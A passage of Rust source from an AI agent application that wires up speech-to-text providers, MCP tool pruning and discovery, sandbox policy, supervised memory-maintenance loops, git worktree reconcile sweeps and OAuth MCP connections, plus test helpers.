            .as_ref()
            .map(|s| s.expose().to_owned()),
        compatible_api_keys: config
            .secrets
            .compatible_api_keys
            .iter()
            .map(|(k, v)| (k.clone(), v.expose().to_owned()))
            .collect(),
        llm_request_timeout_secs: config.timeouts.llm_request_timeout_secs,
        embedding_model: config.llm.embedding_model.clone(),
        gonka_private_key: config
            .secrets
            .gonka_private_key
            .as_ref()
            .map(|s| zeroize::Zeroizing::new(s.expose().to_owned())),
        gonka_address: config
            .secrets
            .gonka_address
            .as_ref()
            .map(|s| s.expose().to_owned()),
        cocoon_access_hash: config
            .secrets
            .cocoon_access_hash
            .as_ref()
            .map(|s| s.expose().to_owned()),
    }
}

fn resolve_search_lsp_server_id(config: &Config) -> Option<String> {
    config
        .mcp
        .servers
        .iter()
        .find(|server| server.id == "mcpls")
        .or_else(|| {
            config.mcp.servers.iter().find(|server| {
                server
                    .command
                    .as_deref()
                    .is_some_and(|command| command.ends_with("mcpls"))
            })
        })
        .map(|server| server.id.to_string())
}

#[cfg(feature = "candle")]
pub(crate) fn apply_candle_stt<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    entry: &zeph_core::config::ProviderEntry,
    language: &str,
) -> zeph_core::agent::Agent<C> {
    let model = entry.stt_model.as_deref().unwrap_or("openai/whisper-tiny");
    match zeph_llm::candle_whisper::CandleWhisperProvider::load(
        model,
        None,
        language,
        entry.stt_model_sha256.as_deref(),
    ) {
        Ok(provider) => {
            tracing::info!("STT enabled via candle-whisper (model: {model})");
            agent.with_stt(Box::new(provider))
        }
        Err(e) => {
            tracing::error!("failed to load candle-whisper: {e}");
            agent
        }
    }
}
pub(crate) fn apply_whisper_stt<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    entry: &zeph_core::config::ProviderEntry,
    language: &str,
    api_key: String,
) -> zeph_core::agent::Agent<C> {
    let model = entry.stt_model.as_deref().unwrap_or("whisper-1");
    let base_url = entry
        .base_url
        .as_deref()
        .unwrap_or("https://api.openai.com/v1");
    let whisper = zeph_llm::whisper::WhisperProvider::new(
        reqwest::Client::clone(&zeph_llm::http::llm_client(60)),
        api_key,
        base_url,
        model,
    )
    .with_language(language);
    tracing::info!(model, base_url, "STT enabled via Whisper API");
    agent.with_stt(Box::new(whisper))
}

/// Apply Cocoon STT to the agent.
///
/// Constructs a [`CocoonClient`] from `entry`'s `cocoon_client_url` and `cocoon_access_hash`
/// fields, then wires up a [`CocoonSttProvider`] using the LLM timeout so that large audio
/// files are not cut off by a short health-check timeout. `status_tx`, when set, is forwarded
/// to the provider so retried transcription requests surface a TUI status message.
///
/// [`CocoonClient`]: zeph_llm::cocoon::CocoonClient
/// [`CocoonSttProvider`]: zeph_llm::cocoon::CocoonSttProvider
pub(crate) fn apply_cocoon_stt<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    entry: &zeph_core::config::ProviderEntry,
    language: &str,
    llm_timeout_secs: u64,
    status_tx: Option<zeph_llm::status::StatusSender>,
) -> zeph_core::agent::Agent<C> {
    let model = entry.stt_model.as_deref().unwrap_or("whisper-1");
    let base_url = entry
        .cocoon_client_url
        .as_deref()
        .unwrap_or("http://localhost:10000");
    let client = std::sync::Arc::new(zeph_llm::cocoon::CocoonClient::new(
        base_url,
        entry.cocoon_access_hash.clone(),
        std::time::Duration::from_secs(llm_timeout_secs),
    ));
    let mut stt = zeph_llm::cocoon::CocoonSttProvider::new(model, client).with_language(language);
    if let Some(tx) = status_tx {
        stt.set_status_tx(tx.with_source(zeph_llm::status::StatusSource::Stt));
    }
    tracing::info!(model, base_url, "STT enabled via Cocoon sidecar");
    agent.with_stt(Box::new(stt))
}

/// Apply MCP tool pruning (LLM-based) configuration to the agent.
///
/// Converts `ToolPruningConfig` into `PruningParams` and optionally resolves a dedicated
/// provider for pruning LLM calls.
pub(crate) fn apply_mcp_pruning<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    config: &zeph_core::config::Config,
) -> zeph_core::agent::Agent<C> {
    let pruning = &config.mcp.pruning;
    if !pruning.enabled {
        return agent;
    }

    let params = zeph_mcp::PruningParams {
        max_tools: pruning.max_tools,
        min_tools_to_prune: pruning.min_tools_to_prune,
        always_include: pruning.always_include.clone(),
    };

    let pruning_provider = if pruning.pruning_provider.is_empty() {
        None
    } else {
        match crate::bootstrap::create_named_provider(&pruning.pruning_provider, config) {
            Ok(p) => {
                tracing::info!(
                    provider = %pruning.pruning_provider,
                    "MCP pruning provider configured"
                );
                Some(p)
            }
            Err(e) => {
                tracing::warn!(
                    provider = %pruning.pruning_provider,
                    "MCP pruning provider resolution failed, using primary: {e:#}"
                );
                None
            }
        }
    };

    agent.with_mcp_pruning(params, true, pruning_provider)
}

/// Apply embedding-based MCP tool discovery configuration to the agent (#2321).
///
/// Converts `ToolDiscoveryConfig` into `DiscoveryParams` and `ToolDiscoveryStrategy`,
/// optionally resolving a dedicated embedding provider for query embeddings.
pub(crate) fn apply_mcp_discovery<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    app: &crate::bootstrap::AppBuilder,
) -> zeph_core::agent::Agent<C> {
    use zeph_core::config::ToolDiscoveryStrategyConfig;
    use zeph_mcp::ToolDiscoveryStrategy;

    let config = app.config();
    let discovery = &config.mcp.tool_discovery;

    let strategy = match discovery.strategy {
        ToolDiscoveryStrategyConfig::Embedding => ToolDiscoveryStrategy::Embedding,
        ToolDiscoveryStrategyConfig::Llm => ToolDiscoveryStrategy::Llm,
        _ => ToolDiscoveryStrategy::None,
    };

    if strategy == ToolDiscoveryStrategy::Llm {
        // Llm is the default — handled by apply_mcp_pruning.
        return agent;
    }

    let params = zeph_mcp::DiscoveryParams {
        top_k: discovery.top_k,
        min_similarity: discovery.min_similarity,
        min_tools_to_filter: discovery.min_tools_to_filter,
        always_include: discovery.always_include.clone(),
        strict: discovery.strict,
    };

    let discovery_provider = if discovery.embedding_provider.is_empty() {
        None
    } else {
        match crate::bootstrap::create_named_provider(&discovery.embedding_provider, config) {
            Ok(p) => {
                tracing::info!(
                    provider = %discovery.embedding_provider,
                    "MCP tool discovery embedding provider configured"
                );
                Some(app.meter_embeddings(p))
            }
            Err(e) => {
                tracing::warn!(
                    provider = %discovery.embedding_provider,
                    "MCP tool discovery provider resolution failed, using primary: {e:#}"
                );
                None
            }
        }
    };

    agent.with_mcp_discovery(strategy, params, discovery_provider)
}

/// Wire a [`zeph_skills::proactive::ProactiveExplorer`] onto the agent from config.
///
/// Resolves the generation provider, builds the explorer, and calls
/// [`Agent::with_proactive_explorer`]. Returns the agent unchanged when
/// `config.skills.proactive_exploration.enabled = false`.
pub(crate) fn apply_proactive_explorer<C: zeph_core::channel::Channel>(
    agent: zeph_core::agent::Agent<C>,
    config: &zeph_core::config::Config,
    primary: &zeph_llm::any::AnyProvider,
    evaluator: Option<std::sync::Arc<zeph_skills::evaluator::SkillEvaluator>>,
    skills_paths: &[std::path::PathBuf],
) -> zeph_core::agent::Agent<C> {
    let exp_cfg = &config.skills.proactive_exploration;
    if !exp_cfg.enabled {
        return agent;
    }

    let output_dir = if let Some(ref dir) = exp_cfg.output_dir {
        std::path::PathBuf::from(dir)
    } else if let Some(first) = skills_paths.first() {
        first.join("generated")
    } else {
        crate::bootstrap::skills::managed_skills_dir().join("generated")
    };

    let provider = if exp_cfg.provider.is_empty() {
        primary.clone()
    } else {
        match crate::bootstrap::create_named_provider(&exp_cfg.provider, config) {
            Ok(p) => p,
            Err(e) => {
                tracing::warn!(
                    provider = %exp_cfg.provider,
                    error = %e,
                    "proactive exploration provider resolution failed, falling back to primary"
                );
                primary.clone()
            }
        }
    };

    let provider = agent.metered(provider, zeph_memory::UsageSource::Background);
    let generator = zeph_skills::SkillGenerator::new(provider, output_dir.clone())
        .with_generation_timeout_ms(exp_cfg.timeout_ms);
    let explorer = zeph_skills::proactive::ProactiveExplorer::new(
        generator,
        evaluator,
        output_dir,
        exp_cfg.max_chars,
        exp_cfg.timeout_ms,
        exp_cfg.excluded_domains.clone(),
    );
    tracing::info!("skills.proactive_exploration: enabled");
    agent.with_proactive_explorer(Some(std::sync::Arc::new(explorer)))
}

/// Wire a [`zeph_memory::compression::promotion::PromotionEngine`] onto the agent from config.
///
/// Resolves the output directory and skill writer, then calls
/// [`Agent::with_promotion_engine`]. Returns the agent unchanged when
/// `config.memory.compression_spectrum.enabled = false` or when no `SkillWriter`
/// could be built (missing provider or skills paths).
pub(crate) fn apply_promotion_engine<C: zeph_core::channel::Channel>(
    agent: zeph_core::agent::Agent<C>,
    config: &zeph_core::config::Config,
    primary: &zeph_llm::any::AnyProvider,
    evaluator: Option<std::sync::Arc<zeph_skills::evaluator::SkillEvaluator>>,
    eval_weights: zeph_skills::evaluator::EvaluationWeights,
    eval_threshold: f32,
    skills_paths: &[std::path::PathBuf],
) -> zeph_core::agent::Agent<C> {
    let spectrum_cfg = &config.memory.compression_spectrum;
    if !spectrum_cfg.enabled {
        return agent;
    }

    let output_dir = if let Some(ref dir) = spectrum_cfg.promotion_output_dir {
        std::path::PathBuf::from(dir)
    } else if let Some(first) = skills_paths.first() {
        first.join("promoted")
    } else {
        crate::bootstrap::skills::managed_skills_dir().join("promoted")
    };

    let Some(writer) = crate::bootstrap::skills::build_skill_writer(
        config,
        primary,
        evaluator,
        eval_weights,
        eval_threshold,
        skills_paths,
        |provider| agent.metered(provider, zeph_memory::UsageSource::Background),
    ) else {
        return agent;
    };

    let promotion_config = zeph_memory::compression::promotion::PromotionConfig {
        min_occurrences: spectrum_cfg.min_occurrences,
        min_sessions: spectrum_cfg.min_sessions,
        cluster_threshold: spectrum_cfg.cluster_threshold,
    };
    let engine = zeph_memory::compression::promotion::PromotionEngine::new(
        writer,
        promotion_config,
        output_dir,
    );
    tracing::info!("memory.compression_spectrum: enabled");
    agent.with_promotion_engine(Some(std::sync::Arc::new(engine)))
}

/// Build a `SandboxPolicy` from the TOML `[tools.sandbox]` config section.
pub(crate) fn sandbox_policy_from_config(
    cfg: &zeph_config::tools::SandboxConfig,
) -> zeph_tools::sandbox::SandboxPolicy {
    use zeph_config::tools::SandboxProfile;
    use zeph_tools::sandbox::SandboxPolicy;
    SandboxPolicy {
        profile: cfg.profile,
        allow_read: cfg.allow_read.clone(),
        allow_write: cfg.allow_write.clone(),
        allow_network: cfg.profile == SandboxProfile::NetworkAllowAll,
        allow_exec: vec![],
        env_inherit: vec![],
        denied_domains: cfg.denied_domains.clone(),
    }
    .canonicalized()
}

/// Spawns the ten ongoing memory-maintenance sweeps shared by every long-lived entry point:
/// eviction, tier-promotion, scene-consolidation, consolidation, forgetting (#5914), plus
/// guidelines, tree-consolidation, hebbian-consolidation, episodic-consolidation, and
/// optical-forgetting (#5979). Extracted (#6180) from four near-identical copies in
/// `src/runner.rs` (CLI/TUI), `src/acp.rs` (`build_acp_deps`), `src/daemon.rs` (`run_daemon`),
/// and `src/serve/deps.rs` (`assemble_serve_deps`) into this single implementation, which all
/// four now call.
///
/// `status_tx` feeds the hebbian-consolidation loop's status updates: `Some` for `runner.rs`/
/// `daemon.rs`, which surface it to a status channel; `None` for `acp.rs`/`serve/deps.rs`, which
/// have no equivalent sink. `skip_eviction` preserves `runner.rs`'s pre-existing `--bare` gate,
/// which (before this extraction) only ever applied to the eviction loop — the other four
/// unconditional loops and five config-gated loops are never skipped in bare mode; the other
/// three callers always pass `false`. `caller` labels the optical-forgetting startup span so
/// traces stay attributable to their entry point.
#[expect(
    clippy::too_many_lines,
    reason = "spawn_memory_maintenance_loops keeps ordered steps together because they share state and control flow"
)]
pub(crate) fn spawn_memory_maintenance_loops(
    app: &crate::bootstrap::AppBuilder,
    memory: &std::sync::Arc<zeph_memory::semantic::SemanticMemory>,
    provider: &zeph_llm::any::AnyProvider,
    supervisor: &zeph_common::TaskSupervisor,
    status_tx: Option<&zeph_llm::status::StatusSender>,
    skip_eviction: bool,
    caller: &str,
) {
    let config = app.config();
    let provider = &app.background_metered(provider.clone());

    if !skip_eviction {
        let store = std::sync::Arc::new(memory.sqlite().clone());
        let embedding = memory.embedding_store().cloned();
        let eviction_cfg = config.memory.eviction.clone();
        let policy = std::sync::Arc::new(zeph_memory::EbbinghausPolicy::default());
        let cancel = supervisor.cancellation_token();
        supervisor.spawn(zeph_common::TaskDescriptor {
            name: "mem-eviction",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                zeph_memory::start_eviction_loop(
                    store.clone(),
                    embedding.clone(),
                    eviction_cfg.clone(),
                    policy.clone(),
                    cancel.clone(),
                )
            },
        });
    }
    {
        let store = std::sync::Arc::new(memory.sqlite().clone());
        let tier_cfg = zeph_memory::TierPromotionConfig {
            enabled: config.memory.tiers.enabled,
            promotion_min_sessions: config.memory.tiers.promotion_min_sessions,
            similarity_threshold: config.memory.tiers.similarity_threshold,
            sweep_interval_secs: config.memory.tiers.sweep_interval_secs,
            sweep_batch_size: config.memory.tiers.sweep_batch_size,
            embed_timeout_secs: config.memory.semantic.embed_timeout_secs,
        };
        let tier_provider = provider.clone();
        let cancel = supervisor.cancellation_token();
        supervisor.spawn(zeph_common::TaskDescriptor {
            name: "mem-tier-promotion",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                zeph_memory::start_tier_promotion_loop(
                    store.clone(),
                    tier_provider.clone(),
                    tier_cfg.clone(),
                    cancel.clone(),
                )
            },
        });
    }
    {
        let store = std::sync::Arc::new(memory.sqlite().clone());
        let scene_provider = app
            .build_scene_provider()
            .unwrap_or_else(|| provider.clone());
        let scene_cfg = zeph_memory::SceneConfig {
            enabled: config.memory.tiers.scene_enabled,
            similarity_threshold: config.memory.tiers.scene_similarity_threshold,
            batch_size: config.memory.tiers.scene_batch_size,
            sweep_interval_secs: config.memory.tiers.scene_sweep_interval_secs,
        };
        let cancel = supervisor.cancellation_token();
        supervisor.spawn(zeph_common::TaskDescriptor {
            name: "mem-scene-consolidation",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                zeph_memory::start_scene_consolidation_loop(
                    store.clone(),
                    scene_provider.clone(),
                    scene_cfg.clone(),
                    cancel.clone(),
                )
            },
        });
    }
    {
        let store = std::sync::Arc::new(memory.sqlite().clone());
        let consolidation_cfg = zeph_memory::ConsolidationConfig {
            enabled: config.memory.consolidation.enabled,
            confidence_threshold: config.memory.consolidation.confidence_threshold,
            sweep_interval_secs: config.memory.consolidation.sweep_interval_secs,
            sweep_batch_size: config.memory.consolidation.sweep_batch_size,
            similarity_threshold: config.memory.consolidation.similarity_threshold,
            llm_timeout_secs: config.memory.consolidation.llm_timeout_secs,
            embed_timeout_secs: config.memory.semantic.embed_timeout_secs,
        };
        let consolidation_provider = app
            .build_consolidation_provider()
            .unwrap_or_else(|| provider.clone());
        let cancel = supervisor.cancellation_token();
        supervisor.spawn(zeph_common::TaskDescriptor {
            name: "mem-consolidation",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                zeph_memory::start_consolidation_loop(
                    store.clone(),
                    consolidation_provider.clone(),
                    consolidation_cfg.clone(),
                    cancel.clone(),
                )
            },
        });
    }
    {
        let store = std::sync::Arc::new(memory.sqlite().clone());
        let forgetting_cfg = zeph_memory::ForgettingConfig {
            enabled: config.memory.forgetting.enabled,
            decay_rate: config.memory.forgetting.decay_rate.get(),
            forgetting_floor: config.memory.forgetting.forgetting_floor.get(),
            sweep_interval_secs: config.memory.forgetting.sweep_interval_secs,
            sweep_batch_size: config.memory.forgetting.sweep_batch_size,
            replay_window_hours: config.memory.forgetting.replay_window_hours,
            replay_min_access_count: config.memory.forgetting.replay_min_access_count,
            protect_recent_hours: config.memory.forgetting.protect_recent_hours,
            protect_min_access_count: config.memory.forgetting.protect_min_access_count,
        };
        let cancel = supervisor.cancellation_token();
        supervisor.spawn(zeph_common::TaskDescriptor {
            name: "mem-forgetting",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                zeph_memory::start_forgetting_loop(
                    store.clone(),
                    forgetting_cfg.clone(),
                    cancel.clone(),
                )
            },
        });
    }
    if config.memory.compression_guidelines.enabled {
        let store = std::sync::Arc::new(memory.sqlite().clone());
        let guidelines_provider = app
            .build_guidelines_provider()
            .unwrap_or_else(|| provider.clone());
        let token_counter = std::sync::Arc::clone(&memory.token_counter);
        let guidelines_cfg = config.memory.compression_guidelines.clone();
        let cancel = supervisor.cancellation_token();
        supervisor.spawn(zeph_common::TaskDescriptor {
            name: "mem-guidelines",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                zeph_memory::start_guidelines_updater(
                    store.clone(),
                    guidelines_provider.clone(),
                    token_counter.clone(),
                    guidelines_cfg.clone(),
                    cancel.clone(),
                )
            },
        });
    }
    if config.memory.tree.enabled {
        let store = std::sync::Arc::new(memory.sqlite().clone());
        let tree_provider = app
            .build_tree_consolidation_provider()
            .unwrap_or_else(|| provider.clone());
        let tree_cfg = zeph_memory::TreeConsolidationConfig {
            enabled: config.memory.tree.enabled,
            sweep_interval_secs: config.memory.tree.sweep_interval_secs,
            batch_size: config.memory.tree.batch_size,
            similarity_threshold: config.memory.tree.similarity_threshold,
            max_level: config.memory.tree.max_level,
            min_cluster_size: config.memory.tree.min_cluster_size,
            embed_timeout_secs: config.memory.semantic.embed_timeout_secs,
        };
        let cancel = supervisor.cancellation_token();
        supervisor.spawn(zeph_common::TaskDescriptor {
            name: "mem-tree-consolidation",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                zeph_memory::start_tree_consolidation_loop(
                    store.clone(),
                    tree_provider.clone(),
                    tree_cfg.clone(),
                    cancel.clone(),
                )
            },
        });
    }
    if config.memory.hebbian.enabled && config.memory.hebbian.consolidation_interval_secs > 0 {
        let store = std::sync::Arc::new(memory.sqlite().clone());
        let hebbian_consolidation_cfg = zeph_memory::HebbianConsolidationConfig {
            consolidation_interval_secs: config.memory.hebbian.consolidation_interval_secs,
            consolidation_threshold: config.memory.hebbian.consolidation_threshold,
            max_candidates_per_sweep: config.memory.hebbian.max_candidates_per_sweep,
            consolidation_cooldown_secs: config.memory.hebbian.consolidation_cooldown_secs,
            consolidation_prompt_timeout_secs: config
                .memory
                .hebbian
                .consolidation_prompt_timeout_secs,
            consolidation_max_neighbors: config.memory.hebbian.consolidation_max_neighbors,
        };
        let hebbian_provider = app
            .build_hebbian_consolidation_provider()
            .unwrap_or_else(|| provider.clone());
        let status_tx_clone =
            status_tx.map(|tx| tx.with_source(zeph_llm::status::StatusSource::Memory));
        let cancel = supervisor.cancellation_token();
        supervisor.spawn(zeph_common::TaskDescriptor {
            name: "mem-hebbian-consolidation",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                zeph_memory::spawn_hebbian_consolidation_loop(
                    store.clone(),
                    hebbian_consolidation_cfg.clone(),
                    hebbian_provider.clone(),
                    status_tx_clone.clone(),
                    cancel.clone(),
                )
            },
        });
    }
    if config.memory.episodic_consolidation.enabled {
        let store = std::sync::Arc::new(memory.sqlite().clone());
        let ep_cfg = zeph_memory::EpisodicConsolidationConfig {
            enabled: config.memory.episodic_consolidation.enabled,
            consolidation_provider: config
                .memory
                .episodic_consolidation
                .consolidation_provider
                .clone(),
            interval_secs: config.memory.episodic_consolidation.interval_secs,
            batch_size: config.memory.episodic_consolidation.batch_size,
            min_age_secs: config.memory.episodic_consolidation.min_age_secs,
            dedup_jaccard_threshold: config.memory.episodic_consolidation.dedup_jaccard_threshold,
        };
        let ep_provider = app
            .build_episodic_consolidation_provider()
            .unwrap_or_else(|| provider.clone());
        let ep_qdrant = memory.embedding_store().cloned();
        let cancel = supervisor.cancellation_token();
        supervisor.spawn(zeph_common::TaskDescriptor {
            name: "mem-episodic-consolidation",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                zeph_memory::start_episodic_consolidation_loop(
                    store.clone(),
                    ep_provider.clone(),
                    ep_cfg.clone(),
                    ep_qdrant.clone(),
                    cancel.clone(),
                )
            },
        });
    }
    if config.memory.optical_forgetting.enabled {
        let store = std::sync::Arc::new(memory.sqlite().clone());
        let optical_provider = app
            .build_optical_forgetting_provider()
            .unwrap_or_else(|| provider.clone());
        let optical_cfg = config.memory.optical_forgetting.clone();
        let forgetting_floor = config.memory.forgetting.forgetting_floor.get();
        let cancel = supervisor.cancellation_token();
        tracing::info_span!("memory.optical_forgetting.startup", caller = %caller).in_scope(|| {
            supervisor.spawn(zeph_common::TaskDescriptor {
                name: "mem-optical-forgetting",
                restart: zeph_common::RestartPolicy::RunOnce,
                factory: move || {
                    zeph_memory::start_optical_forgetting_loop(
                        store.clone(),
                        optical_provider.clone(),
                        optical_cfg.clone(),
                        forgetting_floor,
                        cancel.clone(),
                    )
                },
            });
        });
    }
}

/// Runs the optional startup reconcile-and-quota sweep and, when enabled, registers the
/// periodic reconcile task through `TaskSupervisor` (#5924). This is the single wiring
/// seam for the `zeph-worktree` disk-quota + auto-reconcile feature: `src/runner.rs` is
/// currently the only construction site for the worktree manager (`acp.rs`, `daemon.rs`,
/// and `serve/` have no worktree references today), so calling this helper right after
/// `SubAgentManager::set_worktree_manager` keeps a future ACP/daemon/serve wiring a
/// one-line addition rather than a fourth near-identical copy — the "wire-X-into-
/// acp/serve/daemon" defect class this project has hit 19+ times (see
/// `.claude/rules/continuous-improvement.md`).
///
/// The startup sweep (`cfg.reconcile_on_startup`, default `true`) is awaited inline so a
/// crash-recovered reclaim or a breached quota is visible before the caller proceeds —
/// mirroring `probe_capabilities`/`WorktreeManager::new`, which are already awaited at
/// this point in `runner.rs`. It only ever removes worktrees git itself reports as
/// `prunable` (spec-063 INV-5/INV-6), so it is safe to run unconditionally at every
/// launch.
///
/// The periodic task (`cfg.auto_reconcile_secs > 0`) is registered under the
/// `worktree_reconcile` name with `RestartPolicy::Restart { max: 5, base_delay: 30s }` so
/// a transient git failure inside one tick does not permanently kill the loop.
///
/// `status_tx`, when `Some`, receives a short status line **only** when a sweep actually
/// reclaims a worktree or detects a breached quota — a clean sweep stays silent, per the
/// TUI Rule against surfacing noise on every clean launch (critic gap M7).
pub(crate) async fn spawn_worktree_reconcile(
    wm: &Arc<zeph_worktree::DefaultWorktreeManager>,
    cfg: &zeph_config::WorktreeConfig,
    supervisor: &zeph_common::TaskSupervisor,
    status_tx: Option<&zeph_llm::status::StatusSender>,
) {
    let status_tx = status_tx.map(|tx| tx.with_source(zeph_llm::status::StatusSource::Worktree));
    if cfg.reconcile_on_startup {
        run_worktree_sweep(wm, status_tx.as_ref(), "startup").await;
    }

    if cfg.auto_reconcile_secs > 0 {
        let wm = Arc::clone(wm);
        let interval_secs = cfg.auto_reconcile_secs;
        let status_tx = status_tx.clone();
        let cancel = supervisor.cancellation_token();
        supervisor.spawn(zeph_common::TaskDescriptor {
            name: "worktree_reconcile",
            restart: zeph_common::RestartPolicy::Restart {
                max: 5,
                base_delay: std::time::Duration::from_secs(30),
            },
            factory: move || {
                worktree_reconcile_loop(
                    Arc::clone(&wm),
                    interval_secs,
                    status_tx.clone(),
                    cancel.clone(),
                )
            },
        });
    }
}

/// Periodic reconcile-and-quota sweep loop, supervised via [`spawn_worktree_reconcile`].
///
/// Skips the immediate first tick — the startup sweep (if enabled) already covered
/// launch-time recovery; the periodic task's job is the *next* `interval_secs` boundary.
async fn worktree_reconcile_loop(
    wm: Arc<zeph_worktree::DefaultWorktreeManager>,
    interval_secs: u64,
    status_tx: Option<zeph_llm::status::StatusSender>,
    cancel: tokio_util::sync::CancellationToken,
) {
    let mut ticker = tokio::time::interval(std::time::Duration::from_secs(interval_secs));
    ticker.tick().await;

    loop {
        tokio::select! {
            () = cancel.cancelled() => {
                tracing::debug!("worktree reconcile loop shutting down");
                return;
            }
            _ = ticker.tick() => {}
        }
        run_worktree_sweep(&wm, status_tx.as_ref(), "periodic").await;
    }
}

/// Runs one [`WorktreeManager::sweep`][zeph_worktree::WorktreeManager::sweep] pass and
/// surfaces a status line only when something was actually reclaimed or a quota is
/// actually breached (critic gap M7) — a clean sweep logs at `debug` only.
async fn run_worktree_sweep(
    wm: &zeph_worktree::DefaultWorktreeManager,
    status_tx: Option<&zeph_llm::status::StatusSender>,
    trigger: &str,
) {
    match wm.sweep().await {
        Ok(status) if status.reclaimed > 0 || status.is_over_quota() => {
            let msg = format_quota_status_message(&status);
            tracing::warn!(trigger, %msg, "worktree sweep: action needed");
            if let Some(tx) = status_tx {
                let _ = tx.notice(msg);
            }
        }
        Ok(_) => {
            tracing::debug!(trigger, "worktree sweep: clean, nothing to report");
        }
        Err(e) => {
            tracing::warn!(trigger, error = %e, "worktree sweep failed");
        }
    }
}

/// Formats a [`zeph_worktree::QuotaStatus`] into the one-line status message shown to the
/// user (TUI status channel and CLI/log warning).
fn format_quota_status_message(status: &zeph_worktree::QuotaStatus) -> String {
    let mut parts = Vec::new();
    if status.reclaimed > 0 {
        parts.push(format!("reclaimed {} stale worktree(s)", status.reclaimed));
    }
    if status.over_count {
        parts.push(format!(
            "count over quota ({}/{})",
            status.count,
            status.max_worktrees.unwrap_or_default()
        ));
    }
    if status.over_disk {
        let used_mb = status.total_bytes / 1_048_576;
        let quota_mb = status.disk_quota_bytes.unwrap_or_default() / 1_048_576;
        parts.push(format!("disk usage over quota ({used_mb}MB/{quota_mb}MB)"));
    }
    format!(
        "Worktrees: {} — run `zeph worktree clean`",
        parts.join(", ")
    )
}

/// Subscribe to MCP tool-list changes, then start the refresh task that feeds them.
///
/// Subscribing first closes the race with the refresh task: a `tools/list_changed` event cannot
/// be published before the receiver exists. `spawn_refresh_task` is idempotent, so entry points
/// that share one manager (runner, ACP, daemon) may all call this. With `enabled == false`
/// (bare or safe mode, where no servers connect) only the receiver is returned.
pub(crate) fn start_mcp_tool_refresh(
    manager: &zeph_mcp::McpManager,
    supervisor: Option<&zeph_common::TaskSupervisor>,
    enabled: bool,
) -> tokio::sync::watch::Receiver<Vec<zeph_mcp::McpTool>> {
    let rx = manager.subscribe_tool_changes();
    if enabled {
        manager.spawn_refresh_task(supervisor);
    }
    rx
}

/// Name of the supervised task that authorizes and connects the OAuth MCP servers.
#[cfg(any(feature = "a2a", feature = "acp"))]
pub(crate) const MCP_OAUTH_TASK: &str = "mcp.oauth_deferred";

/// Which part of a process runs the OAuth MCP handshakes of a long-lived entry point.
#[cfg(any(feature = "a2a", feature = "acp"))]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum OAuthStartup {
    /// This entry point connects the OAuth servers.
    Connect,
    /// A sibling transport of the same process connects them (ACP `both`), since a second
    /// handshake would ask the user to authorize again.
    #[cfg_attr(
        not(any(test, feature = "acp-http")),
        expect(
            dead_code,
            reason = "only the ACP HTTP transport has a sibling transport"
        )
    )]
    LeaveToSibling,
}

/// Connect the OAuth MCP servers in the background, which `McpManager::connect_all` skips.
///
/// Spawns [`MCP_OAUTH_TASK`] on `supervisor`; abort it before the manager is torn down. Call it
/// after [`start_mcp_tool_refresh`], so that the tools found later reach the subscribers. Does
/// nothing in safe mode or when no OAuth server is configured.
#[cfg(any(feature = "a2a", feature = "acp"))]
pub(crate) fn start_mcp_oauth_connect(
    manager: &std::sync::Arc<zeph_mcp::McpManager>,
    supervisor: &zeph_common::TaskSupervisor,
    config: &Config,
    startup: OAuthStartup,
) {
    if config.cli.safe_mode || !manager.has_oauth_servers() {
        return;
    }
    match startup {
        OAuthStartup::LeaveToSibling => {
            let servers: Vec<String> = config
                .mcp
                .servers
                .iter()
                .filter(|s| s.oauth.as_ref().is_some_and(|o| o.enabled))
                .map(|s| s.id.to_string())
                .collect();
            tracing::warn!(
                ?servers,
                "this transport does not get the OAuth MCP servers: only the stdio transport \
                 of this process connects them"
            );
        }
        OAuthStartup::Connect => {
            let manager = std::sync::Arc::clone(manager);
            supervisor.spawn(zeph_common::TaskDescriptor {
                name: MCP_OAUTH_TASK,
                restart: zeph_common::RestartPolicy::RunOnce,
                factory: move || {
                    let manager = std::sync::Arc::clone(&manager);
                    async move { manager.connect_oauth_deferred().await }
                },
            });
        }
    }
}

/// Test support: a provider that asks for `calls` in its first reply and then answers in text.
#[cfg(all(test, any(feature = "a2a", feature = "session")))]
pub(crate) fn mock_tool_turn(calls: &[(&str, serde_json::Value)]) -> zeph_llm::any::AnyProvider {
    use zeph_llm::provider::{ChatResponse, ToolUseRequest};

    let requests = calls
        .iter()
        .enumerate()
        .map(|(index, (name, input))| ToolUseRequest {
            id: format!("call-{index}").into(),
            name: (*name).into(),
            input: input.clone(),
        })
        .collect();
    let (provider, _) = zeph_llm::mock::MockProvider::default().with_tool_use(vec![
        ChatResponse::tool_use(None, requests),
        ChatResponse::text("done"),
    ]);
    zeph_llm::any::AnyProvider::Mock(provider)
}

/// Test support: drive `agent` through one turn and return the status of every tool result it
/// showed.
#[cfg(all(test, any(feature = "a2a", feature = "session")))]
pub(crate) async fn tool_statuses_after_turn(
    mut agent: zeph_core::agent::Agent<zeph_core::LoopbackChannel>,
    mut handle: zeph_core::LoopbackHandle,
) -> Vec<zeph_tools::ToolStatus> {
    let message = zeph_core::ChannelMessage {
        text: "go".to_owned(),
        attachments: Vec::new(),
        is_guest_context: false,
        is_from_bot: false,
        owner_key: None,
    };
    handle
        .input_tx
        .send(message)
        .await
        .expect("agent loop is receiving");
    drop(handle.input_tx);
    let mut statuses = Vec::new();
    let mut record = |event| {
        if let zeph_core::LoopbackEvent::ToolOutput(output) = event {
            statuses.push(output.status);
        }
    };
    tokio::time::timeout(std::time::Duration::from_secs(20), async {
        let run = agent.run();
        tokio::pin!(run);
        loop {
            tokio::select! {
                result = &mut run => break result.expect("agent loop ends cleanly"),
                Some(event) = handle.output_rx.recv() => record(event),
            }
        }
    })
    .await
    .expect("agent turn must finish");
    while let Ok(event) = handle.output_rx.try_recv() {
        record(event);
    }
    statuses
}

